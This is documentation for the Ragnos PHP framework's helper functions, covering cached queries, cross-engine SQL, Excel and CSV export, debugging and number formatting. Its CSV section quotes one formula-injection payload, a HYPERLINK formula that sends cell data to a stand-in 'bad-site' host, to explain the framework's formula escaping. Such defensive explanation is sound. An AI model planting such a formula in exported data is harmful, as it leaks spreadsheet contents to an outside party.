# PHP Helpers and Utilities

Ragnos includes a collection of global helper functions designed to speed up common tasks and improve application performance.

!!! note "Where they are available"
    In datasets, queries (`RQueryController`) and dashboards, and in their views, they are already loaded, except the Excel and CSV ones, which are loaded with `helper()` as each example shows. In any other controller, in a `spark` command or in a library, load them yourself before using them:

    ```php
    helper(['Ragnos\Helpers\utiles_helper', 'Ragnos\Helpers\ragnos_helper']);
    ```

## Database and Cache Management

### `getCachedData()`

Executes a raw SQL query and stores the result in the CodeIgniter 4 cache system. It is ideal for heavy queries or reports that do not need real-time data.

```php
function getCachedData(string $sql, array $params = [], ?string $cacheKey = null, int $ttl = 86400): array
```

#### Parameters

| Parameter   | Type     | Description                                                                                                |
| :---------- | :------- | :--------------------------------------------------------------------------------------------------------- |
| `$sql`      | `string` | SQL query to execute.                                                                                      |
| `$params`   | `array`  | (Optional) Array of values for bound parameters (`?`) in query.                                            |
| `$cacheKey` | `string` | (Optional) Unique cache identifier. If `null`, hash generated automatically based on query and parameters. |
| `$ttl`      | `int`    | (Optional) Time To Live in seconds. Default `86400` (24 hours).                                            |

#### Return

Returns an associative `array` with the query results.

#### Usage Example

```php
// In Model or Controller

public function getMetrics()
{
    $sql = "SELECT
                p.productLine,
                SUM(od.quantityOrdered * od.priceEach) as Total
            FROM products p
            JOIN orderdetails od ON p.productCode = od.productCode
            GROUP BY p.productLine";

    // Cache result for 1 hour (3600 seconds) with specific key
    return getCachedData($sql, [], 'dashboard_metrics', 3600);
}
```

#### ⚠️ Warnings and Considerations

1.  **Real-Time Data:** Do not use it for critical data that changes constantly (e.g. real-time inventory with high concurrency, bank balances). The data served can be up to `$ttl` seconds old.
2.  **Cache Invalidation:** If you use a custom `$cacheKey` (like `'dashboard_metrics'`), you can manually clear that cache when data changes using `cache()->delete('dashboard_metrics')`. Automatic keys are harder to manually invalidate.
3.  **Development Environment:** Remember that while you develop and change data, you might see old data until the cache is cleared (`php spark cache:clear`).
4.  **Many users at once:** When the copy expires, a single request runs the query and the rest wait for its result (up to 30 seconds). If someone saved in Ragnos while it was being computed, the result could be older than that change: it is kept for 60 seconds at most, not the whole `$ttl`.
5.  **Delete keys, not the whole cache:** `cache()->clean()` also deletes the password attempt counters and whatever other modules keep there. Use `cache()->delete('key')`, or `cache()->deleteMatching('sql_*')` for automatic keys.

### `releaseSession()`

PHP serves the requests of one session one by one: while a report takes 10 seconds, that user's other tabs wait. This function releases the session so they don't.

```php
public function yearlySales()
{
    $this->checkLogin();
    releaseSession();          // after checkLogin() and before the slow part

    $rows = getCachedData($sql, [], 'yearly_sales', 3600);
    // ...
}
```

After calling it you can still read the session, but anything you write to it (`session()->set()`, flash messages) is no longer saved. The grid, the advanced report, dashboards and the Excel export already call it.

### `portableSql()`

Adapts hand-written SQL to the current engine. Write camelCase names in backticks, as in MySQL; on PostgreSQL they become double quotes; on MySQL/MariaDB and SQLite the SQL is left unchanged (on SQLite, Ragnos also adds `CONCAT()` and `CONCAT_WS()` if the version lacks them). On Oracle it follows the driver's naming rule (`` `customerName` `` → `"customerName"`, `` `gen_usuarios` `` → `"GEN_USUARIOS"`) and also translates `LIMIT`, `CONCAT()` with three or more arguments, `CONCAT_WS()` and `AS` in table aliases, and adds `FROM DUAL` to a `SELECT` without a table. On Firebird it uses the same naming rule, translates `LIMIT`, `CONCAT()`/`CONCAT_WS()` (via `COALESCE` and `||`) and adds `FROM RDB$DATABASE` to a `SELECT` without a table. On SQL Server it turns backticks into brackets (`[customerName]`) and translates `LIMIT` into `OFFSET … FETCH` (adding `ORDER BY (SELECT NULL)` when needed). Single-quoted strings are never touched.

```php
function portableSql(string $sql): string
```

`executeQuery()`, `queryToAssocArray()`, `queryToAssocArrayParams()` and `getCachedData()` already apply it; use it when you run SQL yourself:

```php
$sql = 'SELECT `customerName` AS `Customer` FROM customers WHERE `creditLimit` > ?';
$rows = $this->db->query(portableSql($sql), [50000])->getResultArray();
```

More details in [Ragnos with PostgreSQL](postgresql.md), [Ragnos with SQLite](sqlite.md), [Ragnos with Oracle](oracle.md), [Ragnos with Firebird](firebird.md) and [Ragnos with SQL Server](sqlserver.md).

### `queryToAssocArray()`

Executes a SQL query and transforms the result directly into an associative array `[id => value]`. Extremely useful for populating dropdowns (`<select>`).

```php
function queryToAssocArray(string $sql, string $index_key, string $column_key): array
```

#### Example

```php
// Get category list for Dropdown
$sql = "SELECT id, name FROM categories ORDER BY name ASC";
$options = queryToAssocArray($sql, 'id', 'name');

// Result: [1 => 'Electronics', 2 => 'Home', ...]
```

---

## File Export (Excel & CSV)

### `arrayToXLSXFile()` / `arrayToExcelFile()`

Converts an associative array or data matrix into a native Microsoft Excel (`.xlsx`) file without needing external Composer libraries like PhpSpreadsheet. Generates compact files with modern styling (bold header with custom background fill, clean grid borders, automatic column width calculation, frozen top row pane, and auto-filters).

```php
function arrayToXLSXFile(
    array $results,
    string $fileName = 'temp.xlsx',
    bool $download = true,
    string $sheetName = 'Sheet1',
    array $options = []
): bool
```

#### Parameters

| Parameter | Type | Description |
| :--- | :--- | :--- |
| `$results` | `array` | Associative array or data matrix to export. The array keys of the first item are used as column headers. |
| `$fileName` | `string` | Target file name or path (default: `'temp.xlsx'`). If `.xlsx` extension is omitted, it is appended automatically. |
| `$download` | `bool` | If `true`, sends HTTP download headers to the client browser. If `false`, saves the file to server storage. |
| `$sheetName` | `string` | Spreadsheet tab name (default: `'Sheet1'`). |
| `$options` | `array` | (Optional) Advanced customization and styling options. |

#### Customization Options (`$options`)

| Option | Type | Default | Description |
| :--- | :--- | :--- | :--- |
| `'header_bg'` | `string` | `'1F4E79'` | Header background color in HEX format (e.g. `'107C41'` for Excel green, `'2B579A'` for corporate blue). |
| `'header_color'` | `string` | `'FFFFFF'` | Header text color in HEX format. |
| `'auto_width'` | `bool` | `true` | Calculates and adjusts each column width dynamically based on longest text. |
| `'auto_filter'` | `bool` | `true` | Adds Excel auto-filter dropdown arrows across the header row. |
| `'freeze_header'` | `bool` | `true` | Freezes the first row so headers remain visible when scrolling down. |
| `'custom_widths'` | `array` | `[]` | Explicit custom column widths by column letter or index (e.g. `['A' => 25, 'B' => 40]`). |
| `'typed'` | `bool` | `false` | Reads already formatted texts (`$1,234.50`, `39.06 %`, `15/03/2024`, `40,867`) and writes them as numbers and dates that look the same. *Export selected* uses it. |
| `'locale'` | `string` | the one in `RagnosConfig` | With `'typed'`, how the separators in those texts are read. |
| `'font_name'` | `string` | `'Calibri'` | Typography font family name. |
| `'font_size'` | `int` | `11` | Typography font size in points. |

#### Usage Examples

##### 1. Direct Browser Download in a Controller
```php
namespace App\Controllers;

class Sales extends BaseController
{
    public function exportExcel()
    {
        helper('Ragnos\Helpers\xlsxfiles_helper');

        $db = \Config\Database::connect();
        $orders = $db->table('orders')
            ->select('orderNumber as OrderID, orderDate as Date, status as Status, customerNumber as Customer')
            ->get()
            ->getResultArray();

        // Direct download to user browser as 'sales_report.xlsx'
        arrayToXLSXFile($orders, 'sales_report.xlsx');
    }
}
```

##### 2. Save on Server Storage (for Email Attachments or Batch Jobs)
```php
helper('Ragnos\Helpers\xlsxfiles_helper');

$data = [
    ['id' => 101, 'product' => '4K Monitor', 'price' => 450.00, 'stock' => 12, 'code' => '00123'],
    ['id' => 102, 'product' => 'Mechanical Keyboard', 'price' => 95.50, 'stock' => 30, 'code' => '00456'],
];

$targetPath = WRITEPATH . 'uploads/reports/inventory_' . date('Ymd_His') . '.xlsx';

// Passing download = false saves the file directly to server path
if (arrayToXLSXFile($data, $targetPath, false, 'Inventory')) {
    log_message('info', 'File successfully generated at: ' . $targetPath);
}
```

##### 3. Advanced Styling and Filter Options
```php
helper('Ragnos\Helpers\xlsxfiles_helper');

$clients = [
    ['id' => 1, 'name' => 'Acme Corp', 'balance' => 15200.75, 'active' => true],
    ['id' => 2, 'name' => 'Globex Ltd', 'balance' => -350.00, 'active' => false],
];

arrayToXLSXFile($clients, 'vip_clients.xlsx', true, 'VIP Clients', [
    'header_bg'     => '107C41', // Excel-like green
    'header_color'  => 'FFFFFF', // White text
    'auto_filter'   => true,     // Excel dropdown filters
    'freeze_header' => true,     // Sticky header row
    'custom_widths' => ['A' => 10, 'B' => 35, 'C' => 18, 'D' => 12]
]);
```

---

### `htmlToXLSXFile()` / `htmlToExcelFile()`

Converts HTML content (simple tables or complex Ragnos reports with titles, active filters, date/time, control-break grouping headers, subtotals, and grand summary tables) into a native Microsoft Excel (`.xlsx`) file without requiring external libraries or Composer packages like PhpSpreadsheet.

Numbers, amounts with a symbol (`$1,234.50`), percentages (`39.06 %`) and dates (`DD/MM/YYYY` or `YYYY-MM-DD`, with optional time) reach Excel as numbers and dates, looking the same. Columns with month-first dates (`12/25/2024`) and numbers longer than 15 digits, which Excel can't store in full, stay as text.

It faithfully preserves the report's visual hierarchy, automatically calculates column widths to avoid truncated text, and applies an executive styling palette with distinct colors for headers, groups, subtotals, and grand totals.

```php
function htmlToXLSXFile(
    string $html,
    string $fileName = 'reporte.xlsx',
    bool $download = true,
    string $sheetName = 'Reporte',
    array $options = []
): bool
```

#### Parameters

| Parameter | Type | Description |
| :--- | :--- | :--- |
| `$html` | `string` | HTML content to convert (can be a raw `<table>` or complete `#imprimible` report container). |
| `$fileName` | `string` | Target file name or path (default: `'reporte.xlsx'`). If `.xlsx` extension is omitted, it is appended automatically. |
| `$download` | `bool` | If `true`, sends HTTP headers for direct browser download. If `false`, saves file to local storage. |
| `$sheetName` | `string` | Spreadsheet worksheet tab name (default: `'Reporte'`). |
| `$options` | `array` | (Optional) Advanced customization and styling options. |

#### Customization Options (`$options`)

| Option | Type | Default | Description |
| :--- | :--- | :--- | :--- |
| `'header_bg'` | `string` | `'1F4E79'` | Header background color in HEX format (corporate blue by default). |
| `'header_color'` | `string` | `'FFFFFF'` | Header text color in HEX format. |
| `'title_color'` | `string` | `'1F4E79'` | Main title text color and grand total border accent color in HEX format. |
| `'group_bg'` | `string` | `'E9EEF4'` | Background color for control-break grouping headers in HEX format. |
| `'subtotal_bg'` | `string` | `'F2F4F7'` | Background color for subtotal rows in HEX format. |
| `'grand_bg'` | `string` | `'D9E1F2'` | Background color for grand summary / total rows in HEX format. |
| `'font_name'` | `string` | `'Calibri'` | Typography font family name. |
| `'font_size'` | `int` | `11` | Base typography font size in points. |
| `'auto_width'` | `bool` | `true` | Automatically calculate and adjust column widths according to content. |
| `'locale'` | `string` | `RagnosConfig::$locale` | Locale used to read the table's numbers: with `pt_BR` or `es_ES`, `40.867` is exported as the number 40867 and `1.234,5` as 1234.5. |

#### Usage Examples

##### 1. Export an RSimpleLevelReport Directly
```php
helper('Ragnos\Helpers\xlsxfiles_helper');

$reporte = new \Ragnos\Controllers\RSimpleLevelReport();
$reporte->quickSetup('Top Employees', $datos, ['employeeNumber', 'Empleado', 'TotalVentasTrimestre'], ['Oficina' => ['label' => 'Office']]);

// Generate HTML and convert directly into a real .xlsx file
$html = $reporte->generate();
htmlToXLSXFile($html, 'top_employees.xlsx');
```

##### 2. Native Export via RSimpleLevelReport Instance
The `RSimpleLevelReport` object provides the direct `exportToXLSX()` method:
```php
$reporte = new \Ragnos\Controllers\RSimpleLevelReport();
$reporte->quickSetup('Margin by Line', $datos, ['productLine', 'MargenTotal']);

// Direct download to user browser
$reporte->exportToXLSX('margin_by_line.xlsx');

// Or save on server storage
$reporte->exportToXLSX(WRITEPATH . 'reports/margin.xlsx', false);
```

##### 3. Direct Download via GET Parameter
Any controller using `$reporte->render()` downloads the `.xlsx` when the URL carries `?export=xlsx`, also when it inserts the report into a view:
```text
http://localhost/ragnos/public/index.php/tienda/reportes/mejoresempleados?export=xlsx
```
The request ends at `render()`: any code after it does not run during the download.


### `buildZipPackage()`

Packages a collection of files or string contents into a standard ZIP/XLSX file. Uses the native `\ZipArchive` extension if installed and enabled; otherwise, seamlessly falls back to a pure PHP ZIP packager (leveraging `gzdeflate` from PHP's built-in `zlib` extension). This ensures that `.xlsx` generation works 100% reliably regardless of whether the compiled `php-zip` extension is installed.

```php
function buildZipPackage(string $outputPath, array $entries): bool
```

#### Parameters

| Parameter | Type | Description |
| :--- | :--- | :--- |
| `$outputPath` | `string` | Full filesystem path of the destination `.zip` or `.xlsx` file. |
| `$entries` | `array` | Associative array `['internal/path' => ['type' => 'string'\|'file', 'content' => ...]]`. |


### `arrayToCSVFile()`

Converts an associative array into a standard `.csv` file compatible with Excel and UTF-8 (with BOM included for special characters and accents).

```php
function arrayToCSVFile(
    array $results,
    $fileName = 'temp.csv',
    $download = true,
    $delimiter = ',',
    $enclosure = '"',
    $escape = '',
    bool $escapeFormulas = true
): bool
```

#### Parameters

| Parameter | Type | Description |
| :--- | :--- | :--- |
| `$results` | `array` | Associative data array to export. |
| `$fileName` | `string` | Output file name or target path (default: `'temp.csv'`). |
| `$download` | `bool` | `true` to download in browser, `false` to save to server storage. |
| `$delimiter` | `string` | Delimiter character (default: `','`). |
| `$enclosure` | `string` | Enclosure character (default: `'"'`). |
| `$escape` | `string` | Escape character (default: none, as in the RFC 4180 standard). |
| `$escapeFormulas` | `bool` | `true` (default) neutralizes texts a spreadsheet would run as a formula. |

#### Usage Example

```php
helper('Ragnos\Helpers\csvfiles_helper');

$products = [
    ['id' => 1, 'name' => 'Gaming Laptop', 'price' => 1200.00],
    ['id' => 2, 'name' => 'USB Mouse', 'price' => 25.50],
];

// Direct browser download as Excel-compatible CSV
arrayToCSVFile($products, 'products_catalog.csv');
```

#### Formulas hidden in the data

A CSV can't tell a text from a formula. If someone saves `=HYPERLINK("http://bad-site/?d="&A2,"View")` in a text field, the formula comes alive on the computer of whoever exports and opens the file. That is why `arrayToCSVFile()` puts an apostrophe before texts that start with `=`, `+`, `-` or `@`: Excel shows them as text, apostrophe included. Signed numbers, amounts and phone numbers (`-5.20`, `+52 55 1234`) don't change.

- If a program will read the file, not a person, turn it off with `escapeFormulas: false` so texts come out identical.
- If you build a CSV on your own, use `csvSafeCell($value)` on each cell.
- `.xlsx` files (`arrayToXLSXFile()`, `htmlToXLSXFile()` and the export buttons) don't have this problem: every text is written marked as text, never as a formula.

---

## Debugging and Diagnostics

### `dbgConsola()`

Sends PHP data directly to the developer's browser console. Uses `console.log` via script injection. **Only works in `development` environment.**

```php
function dbgConsola($data, string $label = 'dbgConsola')
```

#### Example

```php
$users = $model->findAll();
dbgConsola($users, 'User List');
// Check Chrome/Firefox console (F12)
```

### `dbgDie()`

Stops the script and returns the provided data in JSON format. Perfect for debugging API/AJAX calls.

```php
function dbgDie($data, int $statusCode = 200): never
```

---

## Format and UI

### `currency()`

Formats numbers as currency with the `RagnosConfig` locale and currency (`$locale` and `$currency`), like `moneyFormat()`. You can pass another locale or currency on each call.

```php
function currency(float|int $number, bool $includeSymbol = true, ?string $locale = null, ?string $currencyCode = null): string
```

#### Example

```php
echo currency(1500.50);                    // "$1,500.50" with es_MX/USD; "R$ 1.500,50" with pt_BR/BRL
echo currency(1500.50, false);             // "1,500.50" or "1.500,50", without symbol
echo currency(1500.50, true, 'es_ES', 'EUR'); // "1500,50 €"
```

### `decimalFormat()` / `percentFormat()`

Format numbers and percentages with the separators of the `RagnosConfig` locale (or the one you pass). `percentFormat()` takes the percentage already expressed in points.

```php
function decimalFormat(float|int|string $num, int $decimals = 2, ?string $locale = null): string
function percentFormat(float|int|string $num, int $decimals = 2, ?string $locale = null): string
```

```php
echo decimalFormat(1234.5);  // "1,234.50" with es_MX; "1.234,50" with pt_BR
echo percentFormat(39.234);  // "39.23 %" with es_MX; "39,23 %" with pt_BR
```

Reports (`RSimpleLevelReport`) also accept the `'percent'` format in `setFieldFormats()`.

### `moneyToNumber()`

Converts an amount typed by the user (`"R$ 1.234,56"`, `"$1,234.56"`, `"1.500"`) to a number. When the text is ambiguous because it has only one kind of separator, it decides with the locale's decimal separator: with `pt_BR` `"1.500"` is 1500 and `"1,5"` is 1.5; with `es_MX` `"1,500"` is 1500 and `"1.5"` is 1.5. The JavaScript (`Ragnos.DOM.moneyToNumber`) follows the same rule with `RagnosConfig.locale`.

```php
function moneyToNumber(string $amt, ?string $locale = null): float
```

### `returnAsJSON()`

Standardizes JSON responses for API or AJAX controllers. Automatically handles HTTP headers and UTF-8 encoding.

```php
function returnAsJSON($data, $statusCode = 200)
```

#### Example

```php
if (!$user) {
    returnAsJSON(['error' => 'User not found'], 404);
}
returnAsJSON($user);
```
